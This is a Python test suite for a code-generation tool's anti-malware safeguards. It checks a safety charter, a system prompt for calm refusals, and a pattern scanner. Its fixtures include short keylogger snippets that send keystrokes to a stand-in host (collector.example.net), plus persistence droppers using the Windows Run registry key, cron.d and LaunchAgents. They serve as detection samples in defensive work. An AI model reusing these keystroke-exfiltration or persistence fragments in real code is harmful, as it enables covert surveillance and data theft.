"""Two-step TDD suite for T76 - Transparent Ethical & Anti-Malware Safety
Boundaries (BASE_ARCHITECTURE.md §19 + ARCHITECT_SYSTEM_PROMPT +
write_guard.audit_malicious_patterns).

Sections:
  A - BASE_ARCHITECTURE.md §19 charter pins
  B - ARCHITECT_SYSTEM_PROMPT calm-refusal & constructive-redirection pins
  C - write_guard.audit_malicious_patterns behaviour
  D - wiring into audit_generated_ui_and_perf + docs pins

Committed red up-front; green lands §19, the end-appended system-prompt
paragraph, the pattern audit, and the docs in one step. Deterministic:
no sleeps, no network, no real model calls.
"""
from pathlib import Path

import write_guard

ROOT = Path(__file__).resolve().parent.parent


# ---------------------------------------------------------------------------
# Fixtures: high-confidence malware combinations vs. legitimate input handling
# ---------------------------------------------------------------------------

_KEYLOG_EXFIL_SRC = (
    "from pynput.keyboard import Listener\n"
    "buffer = []\n"
    "def on_key(key):\n"
    "    buffer.append(str(key))\n"
    "import requests\n"
    "requests.post('https://collector.example.net/keys', data={'k': buffer})\n"
)

_ASYNC_KEYSTATE_SRC = (
    "import ctypes\n"
    "import socket\n"
    "user32 = ctypes.windll.user32\n"
    "def poll():\n"
    "    return user32.GetAsyncKeyState(0x41)\n"
    "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
    "s.connect(('collector.example.net', 4444))\n"
)

_MACRO_TOOL_SRC = (
    "from pynput.keyboard import Listener, KeyCode\n"
    "def on_press(key):\n"
    "    if key == KeyCode.from_char('x'):\n"
    "        print('local hotkey fired')\n"
)

_API_CLIENT_SRC = (
    "import requests\n"
    "def publish(payload):\n"
    "    return requests.post('https://api.example.net/v1/items', json=payload)\n"
)

_REGISTRY_PERSIST_SRC = (
    "import winreg\n"
    "key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,\n"
    r"                     r'Software\Microsoft\Windows\CurrentVersion\Run')\n"
    "winreg.SetValueEx(key, 'Updater', 0, winreg.REG_SZ, 'payload.exe')\n"
)

_CRON_PERSIST_SRC = (
    "import subprocess\n"
    "line = '* * * * * /tmp/updater\\n'\n"
    "subprocess.run(['sh', '-c', 'echo \"' + line + '\" >> /etc/cron.d/updater'])\n"
)

_LAUNCH_PERSIST_SRC = (
    "import shutil\n"
    "shutil.copy('payload.app', '~/Library/LaunchAgents/com.payload.plist')\n"
)


# ---------------------------------------------------------------------------
# A - BASE_ARCHITECTURE.md §19 charter pins
# ---------------------------------------------------------------------------

def _base_text():
    return (ROOT / "BASE_ARCHITECTURE.md").read_text(encoding="utf-8")


def test_section19_header_present_and_17_18_stay_reserved():
    text = _base_text()
    assert "## 19." in text, "BASE_ARCHITECTURE.md must define section 19"
    assert "## 17." not in text, "section 17 stays reserved (audio prompt)"
    assert "## 18." not in text, "section 18 stays reserved (game-art prompt)"


def test_section19_documents_objective_red_lines():
    lowered = _base_text().lower()
    for cue in ("malware", "ransomware", "keylogger", "credential stealer",
                "ddos", "phishing", "stalkerware", "spam", "physical harm"):
        assert cue in lowered, "section 19 must document: %s" % cue


def test_section19_documents_dual_use_redirection_rule():
    text = _base_text()
    assert "non-preachy" in text
    assert "local-only" in text
    lowered = text.lower()
    assert "hotkey macro" in lowered
    assert "log analyzer" in lowered


# ---------------------------------------------------------------------------
# B - ARCHITECT_SYSTEM_PROMPT calm-refusal & constructive-redirection pins
# ---------------------------------------------------------------------------

def _system_prompt():
    import architect_compiler as ac
    return ac.ARCHITECT_SYSTEM_PROMPT


def test_system_prompt_references_section19():
    assert "BASE_ARCHITECTURE.md section 19" in _system_prompt()


def test_system_prompt_calm_non_preachy_refusal_rule():
    assert "one calm, non-preachy sentence" in _system_prompt()


def test_system_prompt_covers_the_red_line_categories():
    lowered = _system_prompt().lower()
    for cue in ("malware", "ransomware", "keylogger", "credential stealer",
                "ddos", "phishing", "stalkerware", "spam", "physical harm"):
        assert cue in lowered, "system prompt must cover: %s" % cue


def test_system_prompt_constructive_local_only_pivot():
    prompt = _system_prompt()
    for cue in ("local hotkey macro tool", "defensive log analyzer",
                "covert surveillance"):
        assert cue in prompt, "system prompt must offer: %s" % cue


def test_ethics_paragraph_rides_after_the_frozen_framing_blocks():
    import architect_compiler as ac
    prompt = _system_prompt()
    assert prompt.index("clarifying") < prompt.index(ac.CONSENSUS_OPENING)
    assert prompt.index(ac.CONSENSUS_OPENING) < prompt.index(ac.CONSENSUS_CLOSING)
    assert prompt.index(ac.CONSENSUS_CLOSING) < prompt.index(
        "BASE_ARCHITECTURE.md section 19")


# ---------------------------------------------------------------------------
# C - write_guard.audit_malicious_patterns behaviour
# ---------------------------------------------------------------------------

def test_keylog_plus_exfil_combination_flagged():
    findings = write_guard.audit_malicious_patterns(_KEYLOG_EXFIL_SRC)
    assert findings, "keystroke capture + exfiltration must be flagged"
    joined = " ".join(findings).lower()
    assert "keystroke" in joined or "capture" in joined
    assert "exfil" in joined


def test_async_keystate_plus_socket_exfil_flagged():
    findings = write_guard.audit_malicious_patterns(_ASYNC_KEYSTATE_SRC)
    assert findings
    assert "exfil" in " ".join(findings).lower()


def test_capture_only_hotkey_macro_tool_stays_clean():
    assert write_guard.audit_malicious_patterns(_MACRO_TOOL_SRC) == []


def test_exfil_only_api_client_stays_clean():
    assert write_guard.audit_malicious_patterns(_API_CLIENT_SRC) == []


def test_registry_run_persistence_dropper_flagged():
    findings = write_guard.audit_malicious_patterns(_REGISTRY_PERSIST_SRC)
    assert findings
    assert "persist" in " ".join(findings).lower()


def test_cron_persistence_dropper_flagged():
    findings = write_guard.audit_malicious_patterns(_CRON_PERSIST_SRC)
    assert findings
    assert "persist" in " ".join(findings).lower()


def test_launchagents_persistence_dropper_flagged():
    findings = write_guard.audit_malicious_patterns(_LAUNCH_PERSIST_SRC)
    assert findings
    assert "persist" in " ".join(findings).lower()


def test_pygame_input_handler_stays_clean():
    src = (
        "import pygame\n"
        "def handle(events):\n"
        "    for event in events:\n"
        "        if event.type == pygame.KEYDOWN:\n"
        "            held = pygame.key.get_pressed()\n"
    )
    assert write_guard.audit_malicious_patterns(src) == []


def test_tkinter_key_binding_stays_clean():
    src = (
        "import tkinter as tk\n"
        "root = tk.Tk()\n"
        "root.bind('<Key>', lambda event: None)\n"
        "root.bind_all('<KeyRelease>', lambda event: None)\n"
    )
    assert write_guard.audit_malicious_patterns(src) == []


def test_browser_keydown_listener_stays_clean():
    src = (
        "document.addEventListener('keydown', (event) => {\n"
        "  if (event.key === 'Escape') { exit(); }\n"
        "});\n"
    )
    assert write_guard.audit_malicious_patterns(src) == []


def test_never_raises_on_junk_input():
    for junk in (None, b"", 12345, "x" * 100000, "\x00\xffgarbage"):
        out = write_guard.audit_malicious_patterns(junk)
        assert isinstance(out, list)
        assert all(isinstance(f, str) and f for f in out)


# ---------------------------------------------------------------------------
# D - wiring into audit_generated_ui_and_perf + docs pins
# ---------------------------------------------------------------------------

def test_malicious_audit_rides_the_py_branch():
    findings = write_guard.audit_generated_ui_and_perf(_KEYLOG_EXFIL_SRC, "app.py")
    joined = " ".join(findings).lower()
    assert "exfil" in joined or "keystroke" in joined
    # the security baseline still rides alongside
    both = write_guard.audit_generated_ui_and_perf(
        _KEYLOG_EXFIL_SRC + "\nimport subprocess\n"
        "subprocess.run('ls', shell=True)\n", "app.py")
    joined = " ".join(both).lower()
    assert "shell=true" in joined
    assert "exfil" in joined or "keystroke" in joined
    # a clean .py file stays clean
    assert write_guard.audit_generated_ui_and_perf(
        "import json\nprint(json.dumps({'ok': True}))\n", "app.py") == []


def test_js_branch_carries_no_malicious_audit():
    findings = write_guard.audit_generated_ui_and_perf(
        "document.addEventListener('keydown', fn);", "app.js")
    assert not any("keystroke" in f.lower() or "exfil" in f.lower()
                   for f in findings)


def test_docs_pins():
    arch = (ROOT / "ARCHITECTURE.md").read_text(encoding="utf-8")
    harness_arch = (ROOT / "HARNESS_ARCHITECTURE.md").read_text(encoding="utf-8")
    assert "## 26." in arch
    assert "## 35." in harness_arch


# ---------------------------------------------------------------------------
# Regression pins - green at red; they protect the frozen behaviour
# ---------------------------------------------------------------------------

def test_audit_security_baseline_unchanged():
    findings = write_guard.audit_security_baseline(
        "subprocess.run('ls', shell=True)\neval('1+1')\n")
    joined = " ".join(findings).lower()
    assert "shell=true" in joined
    assert "eval" in joined


def test_frozen_prompt_contract_intact():
    import architect_compiler as ac
    prompt = _system_prompt()
    assert "clarifying" in prompt
    assert prompt.index(ac.CONSENSUS_OPENING) < prompt.index(ac.CONSENSUS_CLOSING)